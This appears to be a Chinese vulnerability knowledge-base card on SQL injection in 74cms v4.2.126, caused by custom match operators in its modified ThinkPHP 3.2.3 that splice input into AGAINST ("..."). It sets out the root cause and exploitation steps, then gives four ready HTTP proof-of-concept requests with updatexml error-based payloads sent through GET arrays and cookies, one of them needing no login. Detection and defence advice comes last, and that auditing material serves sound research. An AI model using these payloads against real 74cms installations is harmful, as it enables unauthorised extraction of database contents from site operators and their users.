---
id: web-generic-sqli-74cms-thinkphp-match-operator-against-quote-injection
title: 74cms 魔改 ThinkPHP 3.2.3 新增 match/match_mode/match_with 全文检索运算符：AGAINST ("$str") 双引号直接拼接注入，绕过 I() 过滤经数组参数与 Cookie 进入 where（四处前台注入点）
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp32-custom-match-operator-against-quote-sqli
tags:
- web
- php
- thinkphp
- 74cms
- sqli
- where-array
- operator-injection
- fulltext
- cookie
- error-based
cve: []
severity: high
confidence: high
status: verified
affected_versions: 74cms v4.2.126
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1365
  verified_at: '2026-12-18T15:10:54+08:00'
  notes: 已对照原文全文与 28 张图核对：Driver.class.php $exp 新增 match/match_mode/match_with、parseWhereItem 三分支 AGAINST ("$str") 直接拼接（图 08/09）、DEFAULT_FILTER=htmlspecialchars,stripslashes,strip_tags（图 01）、think_filter 正则不含 match*（图 07）、四处入口（AjaxPersonal::company_focus 需普通用户、CompanyService::order_pay_finish 需企业用户、Members::register 免登录 Cookie members_uc_info+POST reg_type=2&utype=2&ucenter=bind&unbind_mobile=1、Members::oauth_reg Cookie members_bind_info）及 updatexml 回显 ~root@localhost 与 SQL 语句（图 15/22/24/28）均与原文一致；IndexController 示例代码为作者本地演示，卡内已说明。affected_versions：原文标题明确写「某cms v4.2.126-前台四处sql注入」且正文称不升级至最新版也可利用，保留 74cms v4.2.126；原文无 CVE。dedup 仅自身命中，related 1 为 TP5.0 BETWEEN 分支非同链；无比赛名/来源残留。
url: /docs/web/generic/sqli/web-generic-sqli-74cms-thinkphp-match-operator-against-quote-injection/
draft: false
kb_aliases:
- 74cms 框架注入
- match 操作符注入
- match_mode 注入
- match_with 注入
- AGAINST 双引号注入
- parseWhereItem match 注入
- 74cms 前台 SQL 注入
- ThinkPHP where 数组 match
---

## 一句话结论

74cms（骑士人才系统）在 ThinkPHP 3.2.3 的 `ThinkPHP/Library/Think/Db/Driver.class.php` 里自定义了 `match` / `match_mode` / `match_with` 三个全文检索运算符并加入 `$exp` 运算符表；`parseWhereItem()` 对它们把 `$val[1]` 用 `implode(' ', ...)` 拼成 `$str` 后直接放进 `AGAINST ("$str")` 的双引号里，完全不做转义。只要 `where(array('字段'=>$可控值))` 的“值”能被构造成数组（`field[0]=match&field[1][0]=...`）且输入不经过 `I()` 的 `DEFAULT_FILTER`（htmlspecialchars 会把 `"` 编码成 `&quot;`）——控制器方法自动绑定的 GET 数组参数、或直接读取的 Cookie——就能用 `"` 闭合 `AGAINST ("...")` 注入 SQL 并以 updatexml 报错回显。原文在 v4.2.126 前台定位到四处可用入口（`AjaxPersonal::company_focus`、`CompanyService::order_pay_finish`、`Members::register` 的 Cookie `members_uc_info`、`Members::oauth_reg` 的 Cookie `members_bind_info`）。

## 原理

- **ThinkPHP 3.2.3 的 where 数组运算符机制**：`where(array('company_id'=>$company_id))` 中当 `$val` 是数组时，`parseWhereItem($key,$val)` 取 `$val[0]` 作为运算符，按 `$exp` 表（`eq/neq/gt/egt/lt/elt/like/in/between/exp/...`）决定拼接方式；客户端可以把 `field[0]=exp&field[1]=...` 这样的数组直接送进 where，运算符由请求控制——这是 TP 3.2 系列 where 数组注入的通用前提。
- **74cms 的魔改**：74cms 基于 TP 3.2.3 重构，在 `Driver.class.php` 的 `$exp` 数组里额外加了 `'match'=>'MATCH','match_mode'=>'MATCH','match_with'=>'MATCH'`，并在 `parseWhereItem()` 中新增三个分支：
  - `preg_match('/^(match)$/',$val[0])` → `$val[1] = array_map("fulltextpad",$val[1]); $str = implode(' ',$val[1]); $whereStr .= 'MATCH (`'.$key.'`) AGAINST ("'.$str.'")';`
  - `match_mode` 分支同上，但拼成 `AGAINST ("$str" IN BOOLEAN MODE)`；
  - `match_with` 分支同上，但拼成 `AGAINST ("$str" WITH QUERY EXPANSION)`。
  - 这三个新增的运算符不在 TP 原版 `think_filter` 的运算符正则里（`^(EXP|NEQ|GT|EGT|LT|ELT|OR|XOR|LIKE|NOTLIKE|NOT BETWEEN|NOTBETWEEN|BETWEEN|NOTIN|NOT IN|IN)$`），所以 `I()` 不会像对 `exp` 那样追加空格来破坏它。
- **注入成因**：`$str` 直接插进 SQL 的双引号字符串内、无转义。payload 里放一个 `"` 闭合 `AGAINST ("`，随后 `)` 闭合 AGAINST 的括号，接 `and updatexml(...)` 等任意表达式，最后 `-- a` 注释掉残余的 `") AND uid = ...`。原文实测错误页：
  `SELECT * FROM qs_personal_focus_company WHERE MATCH (company_id) AGAINST ("aaaaaaa") and updatexml(1,concat(0x7e,(select user())),0) -- a") AND uid = 1 LIMIT 1` → `1105:XPATH syntax error: '~root@localhost'`。
- **绕开 I() 的双引号过滤**：74cms `config.php` 中 `DEFAULT_FILTER => 'htmlspecialchars,stripslashes,strip_tags'`，经 `I()` 取值时双引号会被 htmlspecialchars 转义，payload 失效；因此需要找**不经过 I()** 的入口：
  1. 控制器方法形参自动绑定：`function company_focus($company_id)` / `function order_pay_finish($order_id)`，框架把 GET 数组直接绑到形参，不走 `I()`；
  2. 直接从 Cookie 读取：`cookie('members_uc_info')`、`object_to_array(cookie('members_bind_info'))`，Cookie 原样进入 `$data`/`$user_bind_info` 数组，再作为 where 的 value。
- **为什么成立**：客户端可控的数组 `field[0]=match&field[1][0]=...` 使 `$val[0]` 成为新增运算符 `match`，`$val[1]` 里的 `"` 未被过滤直接进入双引号包裹的 AGAINST 字符串 → 字符串逃逸 → 任意 SQL 表达式（报错/时间盲注）。

## 触发条件

- 目标为 74cms（骑士人才系统）基于 ThinkPHP 3.2.3 的版本（原文 v4.2.126；作者称不升级到最新版也可利用），其 `Driver.class.php` 的 `$exp` 中带有 `match/match_mode/match_with` 自定义运算符。
- 存在把可控值原样作为数组传入 `where(array('字段'=>$value))` 的位置，且输入**不经过 `I()`**：控制器形参自动绑定的 GET 数组参数，或直接读入的 Cookie 数组。
- 请求能以 PHP 数组形式提交（`field[0]=match&field[1][0]=...`）或构造同名 Cookie 数组。
- 报错注入需 MySQL 错误回显（TP 调试页可见 SQL 与 `1105:XPATH syntax error`）；否则可用时间盲注。
- 部分入口需登录：company_focus 普通用户、order_pay_finish 企业用户、oauth_reg 普通/企业用户、register 无需登录。

## 利用步骤

1. 确认 74cms 版本与 TP 底层：`ThinkPHP/Library/Think/Db/Driver.class.php` 的 `$exp` 含 `match`/`match_mode`/`match_with`、`parseWhereItem()` 中三处 `AGAINST ("$str")` 拼接。
2. 搜代码中 `->where(array('字段'=>$外部值))` 且该值来自形参/ Cookie 而非 `I()` 的位置（原文 IDE 全局搜索找到 4 处）。
3. 构造数组参数：`字段[0]=match&字段[1][0]=aaaaaaa%22) and updatexml(1,concat(0x7e,(select user())),0) -- a`，其中 `%22`（`"`）闭合 AGAINST 的双引号、`)` 闭合括号、`-- a` 注释尾部。
4. 按入口附加条件：
   - `AjaxPersonal::company_focus`：普通用户登录；
   - `CompanyService::order_pay_finish`：企业用户登录；
   - `Members::register`：无需登录，POST `reg_type=2&utype=2&ucenter=bind&unbind_mobile=1`，payload 放 Cookie `members_uc_info[mobile][0]=match` / `[mobile][1][0]=...`，加 `X-Requested-With: XMLHttpRequest`；`ucenter=bind` 触发 `cookie('members_uc_info')` 合并进 `$data`，随后 `M('Members')->where(array('mobile'=>$data['mobile']))->select()`；
   - `Members::oauth_reg`：普通/企业用户登录，POST 任意外部平台账号 username/password 通过 `$passport->auth()` 校验，payload 放 Cookie `members_bind_info[type][0]=match` / `[type][1][0]=...`，随后 `M('MembersBind')->where(array('type'=>$user_bind_info['type'],'uid'=>$uid))->find()`。
5. 观察报错回显 `~root@localhost`（updatexml）或时间盲注，枚举库表数据。

## PoC

```http
# 1) AjaxPersonal::company_focus —— 普通用户登录后
GET /index.php?m=&c=AjaxPersonal&a=company_focus&company_id[0]=match&company_id[1][0]=aaaaaaa%22)%20and%20updatexml(1,concat(0x7e,(select%20user())),0)%20--%20a HTTP/1.1
Host: target
Cookie: <普通用户会话>

# 回显：1105:XPATH syntax error: '~root@localhost'
# SQL ：SELECT * FROM `qs_personal_focus_company` WHERE MATCH (`company_id`) AGAINST ("aaaaaaa") and updatexml(1,concat(0x7e,(select user())),0) -- a") AND `uid` = 1 LIMIT 1
# 调用链：company_focus($company_id) -> D('PersonalFocusCompany')->add_focus($company_id,C('visitor.uid'))
#        -> add_focus/check_focus 中 where(array('company_id'=>$company_id,'uid'=>$uid))->find()/delete()
```

```http
# 2) CompanyService::order_pay_finish —— 企业用户登录后
GET /index.php?m=&c=CompanyService&a=order_pay_finish&order_id[0]=match&order_id[1][0]=aaaaaaa%22)%20and%20updatexml(1,concat(0x7e,(select%20user())),0)%20--%20a HTTP/1.1
Host: target
Cookie: <企业用户会话>

# SQL：SELECT * FROM `qs_order` WHERE MATCH (`id`) AGAINST ("aaaaaaa") and updatexml(1,concat(0x7e,(select user())),0) -- a") LIMIT 1
```

```http
# 3) Members::register —— 无需登录（Cookie members_uc_info 经 ucenter=bind 合并进 $data）
POST /index.php?m=&c=Members&a=register HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Cookie: members_uc_info[reg_type]=1; members_uc_info[utype]=2; members_uc_info[mobile][0]=match; members_uc_info[mobile][1][0]=aaaaaaa%22) and updatexml(1,concat(0x7e,(select user())),0) -- a;

reg_type=2&utype=2&ucenter=bind&unbind_mobile=1

# 说明：POST reg_type=2/utype=2 绕过注册流程的提前建号分支；ucenter=bind 触发
#   $uc_user = cookie('members_uc_info'); $data = array_merge($data, $uc_user);
# 再走 if($data['reg_type']==1 && $data['utype']==2){ ... $repeat = M('Members')->where(array('mobile'=>$data['mobile']))->select(); }
# 回显：SELECT * FROM `qs_members` WHERE MATCH (`mobile`) AGAINST ("aaaaaaa") and updatexml(...) -- a")
```

```http
# 4) Members::oauth_reg —— 普通/企业用户登录后（Cookie members_bind_info）
POST /index.php?m=&c=Members&a=oauth_reg HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: members_bind_info[type][0]=match; members_bind_info[type][1][0]=aaaaaaa%22) and updatexml(1,concat(0x7e,(select user())),0) -- a;

username=<平台注册账号>&password=<平台账号密码>

# 源码：$user_bind_info = object_to_array(cookie('members_bind_info'));
#      $info = M('MembersBind')->where(array('type'=>$user_bind_info['type'],'uid'=>$uid))->find();
# 回显：SELECT * FROM `qs_members_bind` WHERE MATCH (`type`) AGAINST ("aaaaaaa") and updatexml(...) -- a")
```

## 变体与关联

- 关联：[[web-generic-sqli-thinkphp32-where-array-operator-unanchored-injection]]（同一 `parseWhereItem()` 的 where 数组运算符注入家族：原版 IN/BETWEEN 未定界正则与 exp 分支；本卡是 74cms 魔改新增 `match/match_mode/match_with` 分支的 `AGAINST ("$str")` 双引号拼接，需要“不过 I()”的输入源）；[[web-generic-sqli-qishicms-jobfairol-resumelist-keyword-double-urldecode]]（同厂商产品线另一入口：keyword 双重 URL 解码后拼进 where 字符串里的 MATCH AGAINST 布尔模式）；[[web-generic-sqli-74cms-admin-category-edit-color-id]]（74cms 后台另一处注入）。
- 变体：`match_mode`（`IN BOOLEAN MODE`）与 `match_with`（`WITH QUERY EXPANSION`）分支同样直接拼 `$str`，可利用点相同；其他不经 `I()` 的输入源（Cookie、Header、`$_REQUEST`/`$_GET` 直取、控制器形参绑定）都可作为入口；报错回显被关时改 `sleep()`/`and if(...)` 时间盲注。
- 审计要点：搜 `Driver.class.php` 的 `$exp` 是否被二次开发追加自定义运算符；搜 `where(array(...))` 中值来自形参或 Cookie 的调用点。
- 防御：删除自定义 `match*` 运算符或对 `$str` 做转义/参数化；不允许客户端决定 `$val[0]` 运算符（服务端固定白名单）；`I()` 对数组递归过滤；输入统一走参数绑定；关闭 TP 调试页；升级 74cms。
- 边界：所有入口的值若都经 `I()`（DEFAULT_FILTER=htmlspecialchars）双引号会被编码，payload 不成立；换行/空格等注释需 `-- `（带空格）或 `#` 视 MySQL 配置。

## 检测与防御

- 检测：请求参数出现 `[0]=match`（或 `match_mode`/`match_with`）与 `[1][0]=` 的嵌套数组结构，值含 `%22`/`"`、`updatexml`/`extractvalue`/`sleep`；Cookie 出现 `members_uc_info[mobile][1][0]`、`members_bind_info[type][1][0]` 这类数组形式键；错误页出现 `MATCH (` 与 `AGAINST ("` 同现的 SQL 和 `XPATH syntax error`；WAF 对数组参数与 SQL 关键字组合告警。
- 防御：修复 `parseWhereItem()` 三个 match 分支（对 `$str` 做 `addslashes` 或用预处理绑定）；从 `$exp` 移除自定义运算符；任何 `where(array('k'=>$v))` 的 `$v` 仅允许字符串并强制经 `I()` 过滤；Cookie 值不得直接进入查询条件；`DEFAULT_FILTER` 保持开启且避免数组透传；关闭 debug 错误回显；升级到修复版本。
